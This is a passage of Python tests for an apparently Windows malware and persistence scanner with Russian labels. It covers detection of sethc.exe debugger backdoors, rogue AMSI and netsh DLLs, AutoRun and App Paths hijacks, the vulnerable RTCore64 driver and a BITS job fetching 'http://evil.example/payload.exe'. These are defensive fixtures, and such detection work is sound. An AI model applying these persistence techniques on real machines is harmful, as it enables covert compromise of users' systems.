    assert deep.collect_quick() == []
    assert calls == [0, 1, 2]


def test_collect_quick_survives_failing_check(monkeypatch):
    def boom(users=()):
        raise RuntimeError('boom')

    monkeypatch.setattr(deep, 'QUICK_CHECKS', (
        ('Плохая', boom, False),
        ('Хорошая', lambda users=(): [deep.DeepItem('Тест', 'ok')], True),
    ))
    items = deep.collect_quick()
    assert [item.title for item in items] == ['ok']


def test_pup_programs_flag_known_names(monkeypatch):
    monkeypatch.setattr(deep, '_uninstall_sources', lambda users=(): [
        (deep.winapi.HKLM, deep._UNINSTALL_BASE, 'HKLM\\Uninstall',
         deep.winapi.VIEW_64)])
    monkeypatch.setattr(
        deep.winapi, 'enum_keys',
        lambda root, path, view=deep.winapi.VIEW_64:
        ['entry'] if path == deep._UNINSTALL_BASE else [])

    def read_value(root, path, name, view=deep.winapi.VIEW_64):
        if name == 'DisplayName':
            return 'SearchProtect Toolbar'
        if name == 'Publisher':
            return 'Some Vendor'
        return None

    monkeypatch.setattr(deep.winapi, 'read_value', read_value)
    items = deep._pup_programs()
    assert len(items) == 1
    assert items[0].category == 'PUP-программы'
    assert items[0].fix_line == ''
    assert items[0].recommended is False


def test_pup_programs_skip_microsoft(monkeypatch):
    monkeypatch.setattr(deep, '_uninstall_sources', lambda users=(): [
        (deep.winapi.HKLM, deep._UNINSTALL_BASE, 'HKLM\\Uninstall',
         deep.winapi.VIEW_64)])
    monkeypatch.setattr(
        deep.winapi, 'enum_keys',
        lambda root, path, view=deep.winapi.VIEW_64:
        ['entry'] if path == deep._UNINSTALL_BASE else [])

    def read_value(root, path, name, view=deep.winapi.VIEW_64):
        if name == 'DisplayName':
            return 'Microsoft Toolbar Component'
        if name == 'Publisher':
            return 'Microsoft Corporation'
        return None

    monkeypatch.setattr(deep.winapi, 'read_value', read_value)
    assert deep._pup_programs() == []


def test_broken_uninstall_entry_is_fixable(monkeypatch):
    monkeypatch.setattr(deep, '_uninstall_sources', lambda users=(): [
        (deep.winapi.HKLM, deep._UNINSTALL_BASE, 'HKLM\\Uninstall',
         deep.winapi.VIEW_64)])
    monkeypatch.setattr(
        deep.winapi, 'enum_keys',
        lambda root, path, view=deep.winapi.VIEW_64:
        ['entry'] if path == deep._UNINSTALL_BASE else [])

    def read_value(root, path, name, view=deep.winapi.VIEW_64):
        values = {'DisplayName': 'Old App',
                  'UninstallString': r'"C:\Missing\uninst.exe"',
                  'SystemComponent': None,
                  'ParentKeyName': None}
        return values.get(name)

    monkeypatch.setattr(deep.winapi, 'read_value', read_value)
    items = deep._broken_uninstall()
    assert len(items) == 1
    assert items[0].category == 'Битые записи программ'
    assert items[0].fix_line == r'RegKey: HKLM\Uninstall\entry'
    assert parse_fixlist(items[0].fix_line)[0].kind == act.REG_KEY


def test_broken_uninstall_skips_live_program(monkeypatch, tmp_path):
    folder = tmp_path / 'app'
    folder.mkdir()
    monkeypatch.setattr(deep, '_uninstall_sources', lambda users=(): [
        (deep.winapi.HKLM, deep._UNINSTALL_BASE, 'HKLM\\Uninstall',
         deep.winapi.VIEW_64)])
    monkeypatch.setattr(
        deep.winapi, 'enum_keys',
        lambda root, path, view=deep.winapi.VIEW_64:
        ['entry'] if path == deep._UNINSTALL_BASE else [])

    def read_value(root, path, name, view=deep.winapi.VIEW_64):
        values = {'DisplayName': 'Live App',
                  'UninstallString': r'"C:\Missing\uninst.exe"',
                  'InstallLocation': str(folder)}
        return values.get(name)

    monkeypatch.setattr(deep.winapi, 'read_value', read_value)
    assert deep._broken_uninstall() == []


def test_providers_flag_missing_network_dll(monkeypatch):
    def read_value(root, path, name, view=deep.winapi.VIEW_64):
        if name == 'ProviderOrder':
            return 'BadNP'
        if name == 'ProviderPath' and path.endswith(
                r'\BadNP\NetworkProvider'):
            return r'C:\Users\u\AppData\bad.dll'
        return None

    monkeypatch.setattr(deep.winapi, 'read_value', read_value)
    monkeypatch.setattr(deep.winapi, 'enum_keys',
                        lambda *args, **kwargs: [])
    items = deep._providers()
    assert len(items) == 1
    assert items[0].category == 'Провайдеры'
    assert items[0].fix_line == ''


def test_command_path_handles_unquoted_and_msiexec():
    assert deep._command_path(
        r'C:\Program Files\7-Zip\Uninstall.exe /S').endswith('Uninstall.exe')
    assert deep._command_path('MsiExec.exe /I{GUID}') == 'MsiExec.exe'


def test_system32_recent_unsigned_files(tmp_path, monkeypatch):
    old = tmp_path / 'old.exe'
    old.write_bytes(b'x')
    old_time = 1_000_000
    os.utime(old, (old_time, old_time))
    fresh = tmp_path / 'fresh.exe'
    fresh.write_bytes(b'x')
    signed = tmp_path / 'signed.exe'
    signed.write_bytes(b'x')
    monkeypatch.setattr(deep, '_signed', lambda path: path.endswith('signed.exe'))
    items = deep._system32_files(tmp_path)
    assert [item.title for item in items] == [str(fresh)]
    assert items[0].category == 'Файлы System32'
    assert items[0].recommended is False


def test_broken_uninstall_skips_entry_without_paths(monkeypatch):
    monkeypatch.setattr(deep, '_uninstall_sources', lambda users=(): [
        (deep.winapi.HKLM, deep._UNINSTALL_BASE, 'HKLM\\Uninstall',
         deep.winapi.VIEW_64)])
    monkeypatch.setattr(
        deep.winapi, 'enum_keys',
        lambda root, path, view=deep.winapi.VIEW_64:
        ['entry'] if path == deep._UNINSTALL_BASE else [])

    def read_value(root, path, name, view=deep.winapi.VIEW_64):
        if name == 'DisplayName':
            return 'AMD PCI Driver'
        return None

    monkeypatch.setattr(deep.winapi, 'read_value', read_value)
    assert deep._broken_uninstall() == []


def test_restrictions_flag_policy_values(monkeypatch):
    explorer = r'SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer'

    def read_values(root, path, view=deep.winapi.VIEW_64):
        if root == deep.winapi.HKLM and path == explorer:
            return {'NoFolderOptions': 1, 'NoRun': 0}
        return {}

    monkeypatch.setattr(deep.winapi, 'read_values', read_values)
    items = deep._restrictions()
    assert len(items) == 1
    assert items[0].category == 'Ограничения системы'
    assert items[0].fix_line.endswith('[NoFolderOptions] 1')
    assert parse_fixlist(items[0].fix_line)[0].kind == act.REG_VALUE


def test_restrictions_flag_restrict_run_list(monkeypatch):
    explorer = r'SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer'

    def read_values(root, path, view=deep.winapi.VIEW_64):
        if root == deep.winapi.HKLM and path == explorer + r'\RestrictRun':
            return {'1': 'regedit.exe'}
        return {}

    monkeypatch.setattr(deep.winapi, 'read_values', read_values)
    items = deep._restrictions()
    assert len(items) == 1
    assert 'regedit.exe' in items[0].title
    assert items[0].fix_line.startswith('RegKey: HKLM\\')


def test_empty_uninstall_keys(monkeypatch):
    guid = '{11111111-1111-1111-1111-111111111111}'
    monkeypatch.setattr(deep, '_uninstall_sources', lambda users=(): [
        (deep.winapi.HKLM, deep._UNINSTALL_BASE, 'HKLM\\Uninstall',
         deep.winapi.VIEW_64)])

    def enum_keys(root, path, view=deep.winapi.VIEW_64):
        if path == deep._UNINSTALL_BASE:
            return [guid, 'AddressBook']
        return []

    monkeypatch.setattr(deep.winapi, 'enum_keys', enum_keys)
    monkeypatch.setattr(deep.winapi, 'read_values',
                        lambda *args, **kwargs: {})
    items = deep._empty_uninstall_keys()
    assert len(items) == 1
    assert items[0].fix_line == f'RegKey: HKLM\\Uninstall\\{guid}'
    assert parse_fixlist(items[0].fix_line)[0].kind == act.REG_KEY


def test_hidden_accounts_skip_default(monkeypatch):
    monkeypatch.setattr(deep.winapi, 'read_values', lambda *args, **kwargs: {
        'DefaultAccount': 0, 'WDAGUtilityAccount': 0, 'secret': 0,
        'visible': 1})
    items = deep._hidden_accounts()
    assert len(items) == 1
    assert 'secret' in items[0].title
    assert parse_fixlist(items[0].fix_line)[0].kind == act.REG_VALUE


def test_eol_software_detects_flash(monkeypatch):
    monkeypatch.setattr(deep, '_uninstall_sources', lambda users=(): [
        (deep.winapi.HKLM, deep._UNINSTALL_BASE, 'HKLM\\Uninstall',
         deep.winapi.VIEW_64)])
    monkeypatch.setattr(deep.winapi, 'enum_keys',
                        lambda *args, **kwargs: ['flash'])

    def read_value(root, path, name, view=deep.winapi.VIEW_64):
        return 'Adobe Flash Player 32.0.0.465' if name == 'DisplayName' else None

    monkeypatch.setattr(deep.winapi, 'read_value', read_value)
    items = deep._eol_software()
    assert len(items) == 1
    assert items[0].category == 'Устаревшее ПО'
    assert items[0].fix_line == ''


def test_security_services_flag_disabled_firewall(monkeypatch):
    services = r'SYSTEM\CurrentControlSet\Services'

    def read_value(root, path, name, view=deep.winapi.VIEW_64):
        if name == 'Start' and path == f'{services}\\mpssvc':
            return 4
        return None

    monkeypatch.setattr(deep.winapi, 'read_value', read_value)
    items = deep._security_services()
    assert len(items) == 1
    assert 'mpssvc' in items[0].title
    assert parse_fixlist(items[0].fix_line)[0].kind == act.REG_SET


def test_associations_flag_replaced_progid(monkeypatch):
    monkeypatch.setattr(deep, '_ASSOCIATION_EXPECTED', {'.exe': 'exefile'})

    def read_value(root, path, name, view=deep.winapi.VIEW_64):
        if path == r'SOFTWARE\Classes\.exe':
            return 'badfile'
        return None

    monkeypatch.setattr(deep.winapi, 'read_value', read_value)
    items = deep._associations()
    assert len(items) == 1
    assert items[0].category == 'Ассоциации файлов'
    assert items[0].fix_line.startswith(
        r'Reg: reg add "HKLM\SOFTWARE\Classes\.exe"')
    assert parse_fixlist(items[0].fix_line)[0].kind == act.REG_SET


def test_associations_skip_standard_handler(monkeypatch):
    monkeypatch.setattr(deep, '_ASSOCIATION_EXPECTED', {'.exe': 'exefile'})

    def read_value(root, path, name, view=deep.winapi.VIEW_64):
        if path == r'SOFTWARE\Classes\.exe':
            return 'exefile'
        if path.endswith(r'exefile\shell\open\command'):
            return '"%1" %*'
        return None

    monkeypatch.setattr(deep.winapi, 'read_value', read_value)
    assert deep._associations() == []


def test_vulnerable_drivers_flag_known_byovd(monkeypatch):
    services = r'SYSTEM\CurrentControlSet\Services'

    def read_value(root, path, name, view=deep.winapi.VIEW_64):
        if path == f'{services}\\RTCore64' and name == 'ImagePath':
            return r'\??\C:\Program Files\MSI Afterburner\RTCore64.sys'
        if path == f'{services}\\RTCore64' and name == 'Start':
            return 3
        return None

    monkeypatch.setattr(deep.winapi, 'enum_keys',
                        lambda *args, **kwargs: ['RTCore64', 'Legit'])
    monkeypatch.setattr(deep.winapi, 'read_value', read_value)
    items = deep._vulnerable_drivers()
    assert len(items) == 1
    assert items[0].category == 'Уязвимые драйверы'
    assert items[0].fix_line == ''
    assert items[0].recommended is False


def test_pup_leftovers_find_named_folder(tmp_path, monkeypatch):
    (tmp_path / 'Conduit').mkdir()
    (tmp_path / 'Microsoft').mkdir()
    monkeypatch.setenv('ProgramData', str(tmp_path))
    monkeypatch.setenv('LOCALAPPDATA', str(tmp_path / 'none'))
    monkeypatch.setenv('APPDATA', str(tmp_path / 'none'))
    monkeypatch.setenv('TEMP', str(tmp_path / 'none'))
    items = deep._pup_leftovers()
    assert len(items) == 1
    assert items[0].category == 'Остатки PUP'
    assert items[0].title.endswith('Conduit')


def test_collect_quick_passes_users(monkeypatch):
    seen = []

    def check(users):
        seen.extend(users)
        return []

    monkeypatch.setattr(deep, 'QUICK_CHECKS', (('Проверка', check, True),))
    deep.collect_quick(['S-1-5-21-1'])
    assert seen == ['S-1-5-21-1']


def test_accessibility_backdoor_via_ifeo(monkeypatch):
    def read_value(root, path, name, view=deep.winapi.VIEW_64):
        if path.endswith(r'Image File Execution Options\sethc.exe') \
                and name == 'Debugger':
            return r'C:\Users\u\AppData\Local\Temp\cmd.exe'
        return None

    monkeypatch.setattr(deep.winapi, 'read_value', read_value)
    monkeypatch.setattr(deep, '_signed', lambda path: True)
    items = deep._accessibility_backdoor()
    assert len(items) == 1
    assert 'sethc.exe' in items[0].title
    assert items[0].fix_line.startswith('RegKey: HKLM\\')


def test_amsi_provider_outside_system(monkeypatch):
    monkeypatch.setattr(deep.winapi, 'enum_keys',
                        lambda *args, **kwargs: ['{GUID}'])
    monkeypatch.setattr(
        deep.winapi, 'read_value',
        lambda root, path, name, view=deep.winapi.VIEW_64:
        r'C:\Users\u\AppData\bad.dll')
    items = deep._amsi_providers()
    assert len(items) == 1
    assert items[0].category == 'Провайдеры AMSI'
    assert items[0].fix_line == ''


def test_netsh_helper_outside_system(monkeypatch):
    monkeypatch.setattr(deep.winapi, 'read_values',
                        lambda *args, **kwargs: {
                            'helper': r'C:\Users\u\AppData\bad.dll'})
    items = deep._netsh_helpers()
    assert len(items) == 1
    assert items[0].category == 'Помощники netsh'


def test_command_autorun_flagged(monkeypatch):
    def read_value(root, path, name, view=deep.winapi.VIEW_64):
        if name == 'AutoRun' and root == deep.winapi.HKCU:
            return r'C:\Users\u\AppData\roaming.bat'
        return None

    monkeypatch.setattr(deep.winapi, 'read_value', read_value)
    items = deep._command_autorun()
    assert len(items) == 1
    assert items[0].fix_line.endswith('[AutoRun] '
                                      r'C:\Users\u\AppData\roaming.bat')


def test_app_paths_hijack(monkeypatch):
    monkeypatch.setattr(deep.winapi, 'enum_keys',
                        lambda *args, **kwargs: ['chrome.exe'])
    monkeypatch.setattr(
        deep.winapi, 'read_value',
        lambda root, path, name, view=deep.winapi.VIEW_64:
        r'C:\Users\u\AppData\bad.exe')
    items = deep._app_paths()
    assert len(items) == 1
    assert 'chrome.exe' in items[0].title


def test_run_ex_keys_flag_entries(monkeypatch):
    def read_values(root, path, view=deep.winapi.VIEW_64):
        if path.endswith(r'\RunEx'):
            return {'1': r'C:\Users\u\AppData\bad.exe'}
        return {}

    monkeypatch.setattr(deep.winapi, 'read_values', read_values)
    items = deep._run_ex_keys()
    assert len(items) == 1
    assert 'RunEx' in items[0].category
    assert parse_fixlist(items[0].fix_line)[0].kind == act.REG_VALUE


def test_dotnet_startup_hooks_flagged(monkeypatch):
    def read_value(root, path, name, view=deep.winapi.VIEW_64):
        if root == deep.winapi.HKLM and name == 'DOTNET_STARTUP_HOOKS':
            return r'C:\Users\u\AppData\hook.dll'
        return None

    monkeypatch.setattr(deep.winapi, 'read_value', read_value)
    items = deep._dotnet_startup_hooks()
    assert len(items) == 1
    assert 'DOTNET_STARTUP_HOOKS' in items[0].fix_line


def test_defender_status_flags_tamper_and_age(monkeypatch):
    monkeypatch.setattr(deep, '_powershell_json', lambda *args, **kwargs: {
        'IsTamperProtected': False, 'RealTimeProtectionEnabled': True,
        'AntivirusSignatureAge': 12})
    items = deep._defender_status()
    titles = [item.title for item in items]
    assert any('Tamper' in title for title in titles)
    assert any('12' in title for title in titles)


def test_rare_persistence_flags_load(monkeypatch):
    def read_value(root, path, name, view=deep.winapi.VIEW_64):
        if name == 'Load' and path.endswith(r'CurrentVersion\Windows'):
            return r'C:\Users\u\AppData\bad.exe'
        return None

    monkeypatch.setattr(deep.winapi, 'read_value', read_value)
    monkeypatch.setattr(deep.winapi, 'enum_keys',
                        lambda *args, **kwargs: [])
    items = deep._rare_persistence()
    assert len(items) == 1
    assert items[0].category == 'Редкие точки закрепления'


def test_autorun_traps_double_extension(monkeypatch):
    def read_values(root, path, view=deep.winapi.VIEW_64):
        if root == deep.winapi.HKCU and path.endswith(r'CurrentVersion\Run'):
            return {'invoice': r'"C:\Users\u\AppData\invoice.pdf.exe"'}
        return {}

    monkeypatch.setattr(deep.winapi, 'read_values', read_values)
    monkeypatch.setattr(deep, '_motw_url', lambda path: '')
    items = deep._autorun_traps(_ctx())
    assert len(items) == 1
    assert 'двойное расширение' in items[0].evidence


def test_recent_files_filters_and_keeps_distinct_paths(tmp_path, monkeypatch):
    temp = tmp_path / 'temp'
    (temp / 'sub').mkdir(parents=True)
    fresh = temp / 'bad.exe'
    fresh.write_bytes(b'x' * 10)
    duplicate = temp / 'sub' / 'bad.exe'
    duplicate.write_bytes(b'x' * 10)
    old = temp / 'old.exe'
    old.write_bytes(b'x' * 10)
    os.utime(old, (1_000_000, 1_000_000))
    browser = temp / 'prefs.js'
    browser.write_bytes(b'{}')
    signed = temp / 'signed.exe'
    signed.write_bytes(b'x' * 10)
    monkeypatch.setenv('TEMP', str(temp))
    for name in ('APPDATA', 'LOCALAPPDATA', 'ProgramData'):
        monkeypatch.setenv(name, str(tmp_path / 'none'))
    monkeypatch.setenv('USERPROFILE', str(tmp_path))
    monkeypatch.setattr(
        deep, '_signed', lambda path: path.endswith('signed.exe'))
    items = deep._recent_files()
    assert len(items) == 2
    assert {item.title.split(' (')[0] for item in items} == {
        str(fresh), str(duplicate)}
    assert items[0].classification == deep.CLASS_REVIEW


def test_bits_jobs_show_url_and_trust_microsoft(monkeypatch):
    monkeypatch.setattr(deep, '_powershell_json', lambda *args, **kwargs: [{
        'DisplayName': 'Edge Component Updater',
        'State': 'Transferred',
        'CreationTime': '2026-12-10T14:19:48',
        'Url': 'http://msedge.b.tlu.dl.delivery.mp.microsoft.com/files/x',
    }])
    items = deep._bits_jobs()
    assert len(items) == 1
    assert 'msedge' in items[0].title
    assert 'домен' in items[0].evidence
    assert items[0].classification == deep.CLASS_REVIEW
    assert items[0].recommended is False


def test_bits_jobs_flag_external_source(monkeypatch):
    monkeypatch.setattr(deep, '_powershell_json', lambda *args, **kwargs: [{
        'DisplayName': 'Update', 'Url': 'http://evil.example/payload.exe'}])
    items = deep._bits_jobs()
    assert len(items) == 1
    assert items[0].classification == deep.CLASS_SECURITY
    assert 'evil.example' in items[0].title
